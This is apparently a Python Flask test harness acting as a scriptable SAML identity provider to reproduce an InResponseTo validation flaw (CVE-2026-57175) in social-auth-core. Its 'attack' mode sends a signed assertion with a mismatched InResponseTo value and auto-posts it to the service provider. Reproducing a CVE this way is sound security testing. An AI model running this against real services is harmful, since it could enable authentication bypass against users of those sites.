"""Minimal scriptable SAML IdP for the social-auth-core InResponseTo case (CVE-2026-57175).
Signs the Assertion with the IdP throwaway key (python3-saml add_sign, RSA-SHA256). Controls
InResponseTo per mode: conforming (echo the AuthnRequest ID) / attack (a mismatched value).
Everything else (Destination, Recipient, Audience, validity) is a conforming, standards response that
the python3-saml SP accepts, so the ONLY attack variable is InResponseTo."""
import base64, os, zlib, uuid, datetime
from flask import Flask, request, Response
from lxml import etree
from onelogin.saml2.utils import OneLogin_Saml2_Utils
from onelogin.saml2.constants import OneLogin_Saml2_Constants as C

PORT = int(os.environ["PORT"])
ACS = os.environ["ACS_REAL"]           # real SP ACS URL the browser posts to
IDP_ENTITY = os.environ["IDP_ENTITY"]
SP_ENTITY = os.environ["SP_ENTITY"]
MODE = os.environ.get("MODE", "conforming")   # conforming | attack
KEY = open("/app/idp.key").read()
CERT = open("/app/idp.crt").read()
CERT_BODY = "".join(l for l in CERT.splitlines() if "CERTIFICATE" not in l)
app = Flask(__name__)


def parse_request(saml_request):
    raw = base64.b64decode(saml_request)
    try:
        xml = zlib.decompress(raw, -15)       # HTTP-Redirect DEFLATE
    except Exception:
        xml = raw
    doc = etree.fromstring(xml)
    rid = doc.get("ID")
    return rid


@app.route("/idp-cert")
def idp_cert():
    return Response(CERT, mimetype="text/plain")


@app.route("/sso")
def sso():
    req_id = parse_request(request.args["SAMLRequest"])
    relay = request.args.get("RelayState", "")
    mode = request.args.get("m", MODE)
    if mode == "attack":
        in_resp = "_" + uuid.uuid4().hex     # mismatched: not the AuthnRequest ID
    else:
        in_resp = req_id
    now = datetime.datetime.utcnow()
    not_after = (now + datetime.timedelta(days=3650)).strftime("%Y-%m-%dT%H:%M:%SZ")
    not_before = (now - datetime.timedelta(minutes=5)).strftime("%Y-%m-%dT%H:%M:%SZ")
    inst = now.strftime("%Y-%m-%dT%H:%M:%SZ")
    aid = "_" + uuid.uuid4().hex
    rid = "_" + uuid.uuid4().hex
    assertion = (
      '<saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" '
      'xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" '
      'xmlns:xs="http://www.w3.org/2001/XMLSchema" '
      'Version="2.0" ID="%s" IssueInstant="%s">'
      '<saml:Issuer>%s</saml:Issuer>'
      '<saml:Subject><saml:NameID Format="urn:oasis:names:tc:SAML:2.0:nameid-format:persistent">rs-tester</saml:NameID>'
      '<saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">'
      '<saml:SubjectConfirmationData NotOnOrAfter="%s" Recipient="%s" InResponseTo="%s"/>'
      '</saml:SubjectConfirmation></saml:Subject>'
      '<saml:Conditions NotBefore="%s" NotOnOrAfter="%s">'
      '<saml:AudienceRestriction><saml:Audience>%s</saml:Audience></saml:AudienceRestriction></saml:Conditions>'
      '<saml:AuthnStatement AuthnInstant="%s" SessionIndex="%s">'
      '<saml:AuthnContext><saml:AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</saml:AuthnContextClassRef></saml:AuthnContext></saml:AuthnStatement>'
      '<saml:AttributeStatement><saml:Attribute Name="uid" NameFormat="urn:oasis:names:tc:SAML:2.0:attrname-format:basic">'
      '<saml:AttributeValue xsi:type="xs:string">rs-tester</saml:AttributeValue></saml:Attribute></saml:AttributeStatement>'
      '</saml:Assertion>'
    ) % (aid, inst, IDP_ENTITY, not_after, ACS, in_resp, not_before, not_after, SP_ENTITY,
         inst, "_" + uuid.uuid4().hex)
    signed_assertion = OneLogin_Saml2_Utils.add_sign(
        assertion, KEY, CERT,
        sign_algorithm=C.RSA_SHA256,
        digest_algorithm=C.SHA256)
    if isinstance(signed_assertion, bytes):
        signed_assertion = signed_assertion.decode()
    # strip XML declaration the signer may prepend
    if signed_assertion.startswith("<?xml"):
        signed_assertion = signed_assertion[signed_assertion.index("?>") + 2:]
    response = (
      '<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" '
      'xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" '
      'ID="%s" Version="2.0" IssueInstant="%s" Destination="%s" InResponseTo="%s">'
      '<saml:Issuer>%s</saml:Issuer>'
      '<samlp:Status><samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/></samlp:Status>'
      '%s</samlp:Response>'
    ) % (rid, inst, ACS, in_resp, IDP_ENTITY, signed_assertion)
    enc = base64.b64encode(response.encode()).decode()
    html = ('<html><body onload="document.forms[0].submit()">'
            '<form method="post" action="%s">'
            '<input type="hidden" name="SAMLResponse" value="%s"/>'
            '<input type="hidden" name="RelayState" value="%s"/></form></body></html>'
            % (ACS, enc, relay.replace('"', "&quot;")))
    return Response(html, mimetype="text/html")


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=PORT, threaded=True)
